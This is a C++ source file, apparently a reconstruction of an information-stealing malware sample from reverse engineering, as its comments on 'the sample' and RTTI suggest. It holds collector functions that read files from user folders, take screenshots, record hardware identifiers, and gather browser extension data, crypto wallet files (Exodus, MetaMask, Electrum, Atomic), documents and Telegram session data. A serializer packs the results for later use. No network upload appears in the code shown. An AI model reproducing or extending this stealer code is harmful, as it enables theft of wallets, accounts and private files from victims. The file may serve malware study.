#include "collectors.h"
#include "common.h"
#include "portable.h"

#include <fstream>
#include <sstream>

namespace mal {

static CredRec read_file_record(const std::string& type, const std::string& path) {
    CredRec r;
    r.type = type;
    r.path = path;
    std::ifstream in(path, std::ios::binary);
    if (in) r.data.assign(std::istreambuf_iterator<char>(in),
                          std::istreambuf_iterator<char>());
    return r;
}

std::vector<CredRec> collect_user_folders(const std::string& home) {
    std::vector<CredRec> out;
    // Original: \Desktop, \Documents, \Downloads, \Pictures, \Videos, \OneDrive
    for (const std::string& dir : port::known_user_folders(home))
        for (const std::string& file : port::list_files(dir, {}))
            out.push_back(read_file_record("user_folder", file));
    return out;
}

std::vector<CredRec> collect_screenshot() {
    std::vector<CredRec> out;
    // The sample logs "Failed to capture screenshot to memory" and writes
    // "screenshot.png". Platform capture is represented by this interface.
    const std::string data = port::screenshot_capture();
    if (!data.empty()) {
        CredRec r;
        r.type = "screenshot";
        r.path = "screenshot.png";
        r.data.assign(data.begin(), data.end());
        out.push_back(r);
    } else {
        log_line(LogLevel::Error, "Failed to capture screenshot to memory");
    }
    return out;
}

std::vector<CredRec> collect_system_info() {
    std::vector<CredRec> out;
    std::ostringstream os;
    os << "computer=" << port::computer_name() << '\n'
       << "cpu=" << port::cpu_brand() << '\n'
       << "mac=" << port::mac_address() << '\n'
       << "gpu=" << port::gpu_name() << '\n'
       << "disk=" << port::disk_serial() << '\n';
    CredRec r;
    r.type = "systeminfo";
    r.path = "systeminfo.txt";
    const std::string s = os.str();
    r.data.assign(s.begin(), s.end());
    out.push_back(r);
    return out;
}

std::vector<CredRec> collect_browser_extensions(const std::string& home) {
    std::vector<CredRec> out;
    // RTTI: extract_browser_extensions() -> vector<FileData>
    for (const std::string browser : {"chrome", "edge", "brave", "firefox", "opera"}) {
        const std::string dir = home + "/" + browser + "/Extensions";
        for (const std::string& file : port::list_files(dir, {".json", ".js", ""}))
            out.push_back(read_file_record("browser_extensions", file));
    }
    return out;
}

std::vector<CredRec> collect_crypto_wallets(const std::string& home) {
    std::vector<CredRec> out;
    for (const std::string wallet : {"Exodus", "MetaMask", "Electrum", "atomic"}) {
        const std::string dir = home + "/" + wallet;
        for (const std::string& file : port::list_files(dir, {".dat", ".json", ""}))
            out.push_back(read_file_record("crypto_wallets", file));
    }
    return out;
}

std::vector<CredRec> collect_keyword_files(const std::string& home) {
    std::vector<CredRec> out;
    for (const std::string& file : port::list_files(home, {".txt", ".docx", ".pdf"}))
        out.push_back(read_file_record("keyword_files", file));
    return out;
}

std::vector<CredRec> collect_telegram(const std::string& home) {
    std::vector<CredRec> out;
    const std::string dir = home + "/Telegram";
    for (const std::string& file : port::list_files(dir, {".db", ".dat", ".json"})) {
        if (file.find("Telegram/") == std::string::npos) continue;
        CredRec r = read_file_record("Telegram/", file);
        if (r.data.empty()) {
            log_line(LogLevel::Info, "Skipping empty Telegram file: " + file);
            continue;
        }
        out.push_back(r);
    }
    return out;
}

std::vector<CredRec> collect_desktop_apps(const std::string& home) {
    std::vector<CredRec> out;
    for (const std::string& file : port::list_files(home + "/Desktop", {".lnk", ".exe"}))
        out.push_back(read_file_record("desktop_apps", file));
    return out;
}

std::vector<uint8_t> serialize_credential(const CredRec& r) {
    std::vector<uint8_t> out;
    auto put_string = [&out](const std::string& s) {
        const uint32_t n = static_cast<uint32_t>(s.size());
        for (int i = 0; i < 4; ++i) out.push_back(static_cast<uint8_t>(n >> (8 * i)));
        out.insert(out.end(), s.begin(), s.end());
    };
    put_string(r.type);
    put_string(r.path);
    const uint32_t n = static_cast<uint32_t>(r.data.size());
    for (int i = 0; i < 4; ++i) out.push_back(static_cast<uint8_t>(n >> (8 * i)));
    out.insert(out.end(), r.data.begin(), r.data.end());
    for (int i = 0; i < 4; ++i) out.push_back(static_cast<uint8_t>(r.flags >> (8 * i)));
    return out;
}

} // namespace mal
